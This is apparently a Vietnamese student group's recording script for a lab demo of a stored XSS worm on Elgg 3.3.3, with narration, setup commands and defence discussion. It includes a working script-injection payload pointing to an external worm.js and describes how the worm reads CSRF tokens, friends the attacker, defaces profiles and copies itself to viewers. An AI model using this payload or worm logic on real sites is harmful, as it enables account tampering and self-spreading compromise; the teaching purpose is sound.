# Kịch bản quay video nộp bài — Stored XSS & XSS Worm (Elgg 3.3.3)

**Nhóm 6 — An toàn máy tính (CompSec K68A4) — Đề tài 06: XSS**
Thời lượng mục tiêu: **9–11 phút**. Quay bằng **Chrome**, DevTools dock bên phải, 2 cửa sổ terminal.

> **Cách dùng:** mỗi cảnh gồm 3 phần — *Màn hình*, *Thao tác*, *Lời thoại*. Phần **Lời thoại** đọc gần như nguyên văn; chỗ `[...]` là hành động/chỉ tay, **không đọc**. Nếu quay một mạch, chỉ cần đọc phần in đậm.

---

## 0. Trước khi bấm Record (5–7 phút)

### 0.1. Đưa lab về trạng thái sạch

**Terminal A** — web server chứa worm (giữ nguyên suốt video):

```powershell
cd C:\Users\User\MyProjects\XSS-WORM-ATMT\experiments\worm_live\worm_payload
python -m http.server 8000 --bind 127.0.0.1
```

**Terminal B** — reset rồi cài payload:

```powershell
cd C:\Users\User\MyProjects\XSS-WORM-ATMT
$env:LAB_PASSWORD = "<mật khẩu lab>"
python experiments\worm_live\tools\reset.py
python experiments\worm_live\tools\seed.py
python experiments\worm_live\tools\verify.py
```

Kỳ vọng trước khi quay:

```text
student_one  Brief = payload   About me = KHÔNG
student_two  sạch
reviewer     sạch
observer     sạch
```

Nếu bảng khác → chạy lại `reset.py` rồi `seed.py`.

### 0.2. Checklist màn hình

- [ ] Chrome (không dùng Cốc Cốc), cửa sổ 1920×1080, zoom 110–125%.
- [ ] DevTools dock phải, tab **Network**: tick **Disable cache**, **bỏ tick Keep log**, bấm **Clear**.
- [ ] Ẩn bookmark bar, tắt thông báo, đóng tab cá nhân.
- [ ] Chỉ mở: tab Elgg, tab `http://127.0.0.1:8000/worm.js`, (tùy chọn) tab README module.
- [ ] Terminal A + B cạnh nhau, font ≥ 14, nền tối cho dễ đọc.
- [ ] Không để lộ `.env`, mật khẩu, token, cookie. Gõ `$env:LAB_PASSWORD` **trước** khi record hoặc che màn hình.
- [ ] Điện thoại/đồng hồ để xa micro; tắt tiếng thông báo Windows.

### 0.3. Diễn tập

Chạy thử toàn bộ một lần (sẽ lây `student_two`), sau đó **reset + seed** rồi mới bấm Record.

---

## 1. Mở đầu — 0:00–0:45

**Màn hình:** slide/README module, hai terminal phía sau.

**Thao tác:** không click; có thể chỉ vào sơ đồ luồng trong README mục 2.

**Lời thoại:**

> Kính chào thầy cô và các bạn. Nhóm em làm đề tài 06 — **Stored XSS và XSS worm**, thực hành trên **Elgg 3.3.3** trong một lab Docker cục bộ của nhóm.
>
> Lab gồm ba phần: website Elgg ở địa chỉ **elgg-lab.test:8081**; cơ sở dữ liệu **MySQL** chạy trong Docker network nội bộ; và một **web server riêng ở 127.0.0.1:8000**, chỉ phục vụ duy nhất file `worm.js`.
>
> Toàn bộ dữ liệu là **giả lập**, chỉ chạy trên máy của nhóm em, không nhắm tới bất kỳ hệ thống thật nào.
>
> Video gồm bốn phần: **một**, lỗ hổng Stored XSS ở trường Brief Description và cách vượt giới hạn 250 ký tự; **hai**, web server chứa `worm.js`; **ba**, worm chạy trên phiên của nạn nhân; **bốn**, worm **tự lan** sang nạn nhân tiếp theo. Cuối cùng, nhóm em kiểm chứng bằng dữ liệu thô trong MySQL.

**Bằng chứng cần quay:** sơ đồ luồng (nếu có slide) — không cần thao tác.

---

## 2. Phần 1 — Brief Description và giới hạn 250 ký tự — 0:45–3:00

**Màn hình:** Chrome, tab `http://elgg-lab.test:8081/`.

**Thao tác:**

1. Đăng nhập `student_one`.
2. Mở `http://elgg-lab.test:8081/profile/student_one/edit`.
3. Chỉ vào ô **Brief Description** (đang chứa thẻ `<script ...>`).
4. F12 → **Console**, gõ:
   ```js
   document.querySelector('[name=briefdescription]').maxLength
   ```
   → `250`.
5. Dán thử một chuỗi dài hơn 250 ký tự vào ô → thấy bị cắt ở 250.
   Sau đó **Ctrl+Z** hoặc tải lại trang, **tuyệt đối không bấm Save**.
6. Trong Console, kiểm tra độ dài payload:
   ```js
   '<script src="http://127.0.0.1:8000/worm.js"></script>'.length
   ```
   → `53`.
7. Mở `http://elgg-lab.test:8081/profile/student_one`, **Ctrl+U** (view source), **Ctrl+F** `worm.js` → thấy thẻ script nằm nguyên trong HTML.

**Lời thoại:**

> Đây là giao diện Elgg của lab, đang đăng nhập **student_one** — tài khoản tấn công. Nhóm em vào **Edit profile**. Trường **Brief Description** là phần mô tả ngắn của hồ sơ, và trong bài này nó chính là **vector chèn payload**.
>
> [chỉ vào ô] Trong ô đang có một thẻ script dài **53 ký tự**, trỏ tới file `worm.js` trên web server bên ngoài.
>
> [Console] Nhóm em kiểm tra giới hạn của trường này: `maxLength` trả về **250**. Nghĩa là trường chỉ nhận tối đa 250 ký tự.
>
> [dán chuỗi dài] Khi dán một chuỗi dài hơn, trình duyệt **tự cắt ở 250**. [Ctrl+Z, không Save]
>
> Một worm **tự chứa toàn bộ logic** — kết bạn, sửa hồ sơ, chép payload — sẽ dài hàng nghìn ký tự, nên không thể nhét vào đây. Vì vậy nhóm em dùng cách **chèn một thẻ script ngắn**, gọi là *link approach*: payload chỉ **53 ký tự**. [Console] Độ dài thẻ đúng là 53.
>
> [Ctrl+U] Nhìn vào source của hồ sơ: thẻ script nằm **nguyên vẹn** trong HTML trả về, không bị mã hoá. Đây là bằng chứng của **Stored XSS**: dữ liệu người dùng được lưu vào cơ sở dữ liệu, rồi xuất ra trình duyệt dưới dạng HTML.
>
> Trong bản **baseline**, hàm lọc `filter_tags` đã bị vô hiệu hoá và view `output/text` xuất thẳng giá trị, nên thẻ script lọt qua. Đây là **lỗi gốc** mà nhóm em sẽ khai thác.

**Bằng chứng cần quay:** ô nhập + `maxLength = 250` + chuỗi bị cắt + payload 53 + source có thẻ script.

> **Cảnh báo:** không gõ câu lệnh Console vào ô Brief Description, và không bấm Save sau khi dán chuỗi dài. Nếu lỡ lưu → chạy lại `seed.py` trước khi sang Phần 2.

---

## 3. Phần 2 — Web server chứa `worm.js` — 3:00–4:30

**Màn hình:** Terminal A + Chrome tab `http://127.0.0.1:8000/worm.js`.

**Thao tác:**

1. Chỉ vào Terminal A, đọc lệnh:
   ```powershell
   cd C:\Users\User\MyProjects\XSS-WORM-ATMT\experiments\worm_live\worm_payload
   python -m http.server 8000 --bind 127.0.0.1
   ```
2. Mở tab `http://127.0.0.1:8000/worm.js` → thấy mã JavaScript.
3. Mở file `worm_payload/worm.js` trong VS Code, chỉ 3 khối `(a)`, `(b)`, `(c)`.

**Lời thoại:**

> Đây là **web server bên ngoài origin Elgg**. Nhóm em chạy `python -m http.server` với `--bind 127.0.0.1` — nghĩa là **chỉ máy này truy cập được**, không lộ ra mạng LAN. Thư mục chỉ chứa đúng một file `worm.js`, nên không lộ mã nguồn của tool.
>
> [tab worm.js] Đây là toàn bộ mã worm. Nó có **ba hành động**, đúng theo yêu cầu bài tập:
>
> **(a)** gửi GET tới `action/friends/add` để **tự kết bạn** với tài khoản tấn công, GUID **56**;
>
> **(b)** gửi POST tới `action/profile/edit`, **ghi lại đúng payload** vào Brief Description của nạn nhân — đây là **cơ chế tự lan**;
>
> **(c)** cùng request đó, đổi **About me** thành *“Tài khoản đã bị Hack”*.
>
> Mã có hai lớp an toàn: **guard hostname** — nếu file bị đưa ra khỏi lab, hostname khác `elgg-lab.test` thì dừng ngay, không đọc token, không gửi request; và cờ `window.__wormRan` để mỗi trang chỉ chạy **một lần**, tránh hai request đua nhau.
>
> Vì `elgg.js` nằm cuối trang, worm **chờ tối đa 10 giây** cho đối tượng `elgg` sẵn sàng, rồi mới lấy **token CSRF** và **GUID** của phiên nạn nhân.

**Bằng chứng cần quay:** terminal `http.server`, tab `worm.js`, source 3 khối (a)(b)(c), guard hostname.

---

## 4. Phần 3 — Tấn công nạn nhân 1 — 4:30–7:00

**Màn hình:** Chrome, DevTools → **Network**.

**Thao tác:**

1. Đăng xuất `student_one`, đăng nhập **`student_two`**.
2. F12 → Network: tick **Disable cache**, **Clear**, bỏ tick **Keep log**.
3. Mở `http://elgg-lab.test:8081/profile/student_one`, **Ctrl+F5**.
4. Trong Network, tìm `worm.js` → **Status 200** (từ `127.0.0.1:8000`).
5. Console gõ `window.__wormLab` → `{status: "done:200"}` (sau 2–3 giây).
6. **F5** lại hồ sơ, kiểm tra:
   - **About me** = *“Tài khoản đã bị Hack”*.
   - **More → Friends** → có **Student One**.
   - **Ctrl+U** → Brief Description chứa `<script src="http://127.0.0.1:8000/worm.js"></script>`.

**Lời thoại:**

> Bây giờ nhóm em đăng xuất `student_one` và đăng nhập **`student_two`** — nạn nhân thứ nhất. [Network] Nhóm em bật **Disable cache** và xoá log.
>
> Nhóm em mở hồ sơ `student_one` — **chỉ mở, không bấm gì cả**. [chỉ dòng worm.js] Trình duyệt của `student_two` **tự tải** `worm.js` từ `127.0.0.1:8000` với status **200**. Đây là điểm mấu chốt: script từ **origin khác** vẫn được tải và chạy **trong origin Elgg**, nên nó dùng được cookie phiên và token CSRF của nạn nhân.
>
> [Console] Sau 2–3 giây, `window.__wormLab` báo **done:200** — nghĩa là POST `profile/edit` đã thành công.
>
> [F5] Bây giờ hồ sơ `student_two` đã bị thay đổi: **About me** hiện *“Tài khoản đã bị Hack”*; **More → Friends** có **Student One** — tự kết bạn ngoài ý muốn; và **Brief Description** đã chứa payload.
>
> [Ctrl+U] Source cho thấy thẻ script đã được **chép sang hồ sơ `student_two`**. Nghĩa là hồ sơ này trở thành **điểm phát tán mới** — không cần ai tương tác thêm.

**Bằng chứng cần quay:** Network `worm.js 200`, `window.__wormLab`, About me, Friends, view-source có thẻ script.

> **Nếu chưa thấy thay đổi:** chờ 2–3 giây rồi F5; kiểm tra server 8000 còn chạy; xem Console có lỗi `net::...` không.

---

## 5. Phần 4 — Tự lan truyền — 7:00–8:45

**Màn hình:** Chrome, DevTools Network.

**Thao tác:**

1. Đăng xuất `student_two`, đăng nhập **`reviewer`**.
2. **Không** mở hồ sơ `student_one`. Mở `http://elgg-lab.test:8081/profile/student_two`.
3. Network: thấy `worm.js` **200** (lần tải mới, từ hồ sơ `student_two`).
4. Chờ 2–3 giây, **F5**, kiểm tra hồ sơ `reviewer`: About me bị đổi, Friends có **Student One**, Brief chứa payload.

**Lời thoại:**

> Tiếp theo, nhóm em đăng xuất `student_two` và đăng nhập **`reviewer`**. Lần này nhóm em **cố tình không mở** hồ sơ gốc `student_one`, mà mở hồ sơ **`student_two`** — hồ sơ vừa bị lây ở bước trước.
>
> [Network] `worm.js` **lại được tải**, status 200. [F5] Và `reviewer` cũng bị đổi **About me**, kết bạn với **Student One**, Brief Description chứa payload.
>
> Như vậy chuỗi lây là **student_one → student_two → reviewer**, chỉ cần **xem hồ sơ**, không cần click hay nhập gì. Đây chính là **self-propagation** — điểm khác biệt giữa một lỗi XSS đơn lẻ và một **XSS worm**.

**Bằng chứng cần quay:** Network `worm.js 200` khi mở hồ sơ `student_two`, hồ sơ `reviewer` bị thay đổi.

---

## 6. Phần 5 — Xác minh bằng dữ liệu thô — 8:45–10:00

**Màn hình:** Terminal B.

**Thao tác:**

```powershell
python experiments\worm_live\tools\verify.py --db
```

Chỉ vào bảng HTTP và phần MySQL bên dưới.

**Lời thoại:**

> Để chốt bằng chứng, nhóm em kiểm tra ở **tầng dữ liệu**, không chỉ giao diện.
>
> [bảng] Bảng HTTP cho thấy `student_two` và `reviewer` đều có **Brief chứa payload**, **About me bị đổi**, và **kết bạn với tài khoản tấn công**; `observer` vẫn sạch — đúng kịch bản.
>
> [phần DB] Phần dưới là dữ liệu thô trong MySQL: annotation `profile:briefdescription` của GUID 56, 57, 58 chứa đúng thẻ script; `profile:description` của 57 và 58 chứa thông báo hack; bảng quan hệ `friend` có **57 → 56** và **58 → 56**.
>
> Nhóm em nhấn mạnh: **Brief Description là vector chèn**; **About me chỉ là đích bị ghi đè** — worm ghi vào đó để làm bằng chứng, không phải đường lây.

**Bằng chứng cần quay:** bảng `verify.py`, các dòng annotation và quan hệ friend.

> Nếu `--db` lỗi vì Docker: bỏ `--db`, chỉ quay bảng HTTP và nói *“phần DB nhóm em kiểm tra riêng, kết quả tương tự”*.

---

## 7. Phần 6 — Kết luận và dọn dẹp — 10:00–11:00

**Màn hình:** quay lại slide/README; sau đó Terminal B chạy reset.

**Thao tác:**

```powershell
python experiments\worm_live\tools\reset.py
python experiments\worm_live\tools\verify.py
```

**Lời thoại:**

> Kết luận: lỗi gốc nằm ở việc **dữ liệu người dùng được lưu và trình duyệt diễn giải thành mã**. Giới hạn **250 ký tự không phải biện pháp phòng thủ** — nó chỉ buộc payload phải ngắn và trỏ ra file ngoài.
>
> Phòng thủ đúng gồm: **lọc và kiểm tra input**; **output encoding đúng ngữ cảnh**; **Content Security Policy chặt**. Stack defense của nhóm em ở cổng 8082 đặt `script-src 'self'`, nên **chặn** script từ `127.0.0.1:8000` — đó là điểm so sánh. Tuy nhiên CSP đó vẫn có `'unsafe-inline'`, nên **không chặn được inline XSS**; đây là giới hạn nhóm em ghi nhận.
>
> **HttpOnly** chỉ giảm thiệt hại khi cookie bị đọc, **không ngăn script chạy** — và worm này không cần đọc cookie, vì trình duyệt tự gửi cookie theo request.
>
> Demo dùng **dữ liệu giả lập**, chỉ trên localhost. Sau khi quay, nhóm em **reset hồ sơ**, không xoá volume, không reset database.
>
> [chạy reset] Đây là kết quả sau reset — cả bốn hồ sơ đã sạch, quan hệ bạn bè đã được xoá.
>
> Cảm ơn thầy cô và các bạn đã theo dõi.

**Bằng chứng cần quay:** output `reset.py` + bảng `verify.py` sạch.

---

## Phụ lục A — Câu hỏi thầy cô có thể hỏi

| Câu hỏi | Trả lời ngắn |
| --- | --- |
| Vì sao script từ origin khác vẫn chạy được? | Thẻ `<script src>` không bị CORS chặn; trình duyệt tải file từ `127.0.0.1:8000` rồi thực thi **trong origin của trang Elgg**, nên dùng được phiên đăng nhập. |
| Tại sao cần token CSRF? | Elgg kiểm tra `__elgg_ts` / `__elgg_token` cho mọi action; worm đọc các giá trị này từ `elgg.security.token` của chính trang nạn nhân. |
| Khác gì worm self-contained? | Vì giới hạn 250 ký tự, worm dùng **link approach**: payload chỉ là thẻ script 53 ký tự trỏ tới file ngoài; logic nằm trong `worm.js`. |
| Nếu nạn nhân không mở hồ sơ? | Worm chỉ chạy khi có người **xem** hồ sơ chứa payload — mô hình lây theo lượt xem (view-based). |
| Vì sao dùng `127.0.0.1` mà không phải `localhost`? | Tránh Chrome phân giải `localhost` sang IPv6 `::1` khi server chỉ bind IPv4. |
| Vì sao bind `127.0.0.1`? | Giới hạn phạm vi: chỉ máy chạy lab truy cập được, không lộ file ra LAN. |
| CSP của defense có chặn hoàn toàn không? | `script-src 'self'` chặn script ngoài origin, nhưng `'unsafe-inline'` vẫn cho inline script → **không** chặn hết. |
| HttpOnly có ngăn được worm? | Không. HttpOnly ngăn JavaScript đọc cookie, nhưng trình duyệt vẫn tự gửi cookie kèm request; worm không cần đọc cookie. |
| Vì sao About me bị đổi? | Action `profile/edit` cập nhật cả `description`; đây là **hệ quả**, còn vector chèn vẫn là Brief Description. |
| Làm sao dọn dẹp? | `reset.py` đặt lại Brief, xoá About me và quan hệ bạn bè; không xoá volume/DB. |

---

## Phụ lục B — Lỗi thường gặp khi đang quay

| Hiện tượng | Xử lý tại chỗ | Câu nói để tiếp tục |
| --- | --- | --- |
| `worm.js` failed, Network đỏ | Kiểm tra Terminal A còn chạy; Clear Network; Ctrl+F5 | *“Server vừa không phản hồi, em tải lại trang.”* |
| Không thấy `worm.js` trong Network | Chưa seed, sai profile, hoặc server tắt | *“Em kiểm tra lại trạng thái lab.”* |
| About me có nhãn nhưng trống | Hai POST đua nhau → chạy `reset.py` rồi demo lại | *“Em khôi phục hồ sơ và làm lại bước này.”* |
| Trang hiện dữ liệu cũ | Ctrl+F5; xoá cache Elgg | *“Em hard-refresh để bỏ cache.”* |
| `403`/`404` khi mở `:8081` | Thiếu dòng hosts hoặc baseline chưa chạy | *“Em kiểm tra lại hosts và Docker.”* |
| Seed báo sai mật khẩu | `LAB_PASSWORD` không khớp hash trong `.env` | *“Em kiểm tra lại mật khẩu lab.”* |
| DevTools còn dòng đỏ cũ | Bỏ tick **Keep log**, bấm **Clear**, reload | *“Em xoá log cũ để các bạn thấy request mới.”* |

> Khi lỗi, **đừng hoảng**: nói câu xử lý, thao tác, rồi tiếp tục. Có thể cắt (cut) đoạn lỗi khi dựng video.

---

## Phụ lục C — Bảng lệnh nhanh

```powershell
# Terminal A — web server (giữ suốt video)
cd C:\Users\User\MyProjects\XSS-WORM-ATMT\experiments\worm_live\worm_payload
python -m http.server 8000 --bind 127.0.0.1

# Terminal B — chuẩn bị / kiểm tra / khôi phục
cd C:\Users\User\MyProjects\XSS-WORM-ATMT
$env:LAB_PASSWORD = "<mật khẩu lab>"

python experiments\worm_live\tools\reset.py
python experiments\worm_live\tools\seed.py
python experiments\worm_live\tools\verify.py
python experiments\worm_live\tools\verify.py --db
python experiments\worm_live\tools\reset.py
```

URL dùng trong video:

| Mục | URL |
| --- | --- |
| Elgg | `http://elgg-lab.test:8081/` |
| Sửa hồ sơ attacker | `http://elgg-lab.test:8081/profile/student_one/edit` |
| Hồ sơ attacker | `http://elgg-lab.test:8081/profile/student_one` |
| Hồ sơ nạn nhân 1 | `http://elgg-lab.test:8081/profile/student_two` |
| Bạn bè nạn nhân | `http://elgg-lab.test:8081/friends/student_two` |
| Worm server | `http://127.0.0.1:8000/worm.js` |

Tài khoản: `student_one` (GUID 56, attacker), `student_two` (57), `reviewer` (58), `observer` (59). Bốn tài khoản dùng **cùng mật khẩu lab**.

---

## Phụ lục D — Đối chiếu yêu cầu bài nộp

| Yêu cầu | Cảnh trong video | Bằng chứng |
| --- | --- | --- |
| Stored XSS ở Brief Description | Phần 1 | source hồ sơ chứa `<script src=...>` |
| Bypass giới hạn 250 ký tự | Phần 1 | `maxLength = 250`, payload 53 ký tự |
| Dựng web server chứa `.js` | Phần 2 | terminal `http.server`, tab `worm.js` |
| Tự kết bạn với tài khoản tấn công | Phần 3 | Friends có Student One |
| Chép payload sang hồ sơ nạn nhân | Phần 3 | source hồ sơ nạn nhân |
| Đổi About me thành “Tài khoản đã bị Hack” | Phần 3 | About me trên giao diện |
| Tự lan truyền | Phần 4 | reviewer bị lây từ hồ sơ student_two |
| Kiểm chứng dữ liệu | Phần 5 | bảng `verify.py --db` |

**Định dạng nộp gợi ý:** MP4 1080p, tiếng rõ, tên file `Nhom6_XSS-Worm_Demo.mp4`; kèm `verify.py --db` (ảnh/text) nếu thầy cô yêu cầu.

---

## Phụ lục E — Phân công gợi ý

| Vai trò | Việc |
| --- | --- |
| Người thuyết minh | Đọc lời thoại, giữ nhịp, chỉ tay đúng chỗ |
| Người thao tác | Click/terminal đúng thứ tự, xử lý lỗi |
| Người quay/giám sát | Quay màn hình + kiểm tra checklist, nhắc thời gian |

Nếu quay một người: đặt sẵn 2 terminal + Chrome, dùng phím tắt (Alt+Tab) và đọc chậm; quay 2–3 lần rồi chọn bản tốt nhất.

---

## Phụ lục F — Sau khi quay

1. Xem lại video, đảm bảo **không lộ** mật khẩu/token/cookie/`.env`.
2. Kiểm tra đủ 4 phần + cảnh tự lan + xác minh.
3. Chạy `reset.py` (nếu chưa) để trả lab về trạng thái sạch.
4. Đặt tên file và nộp theo quy định của lớp.
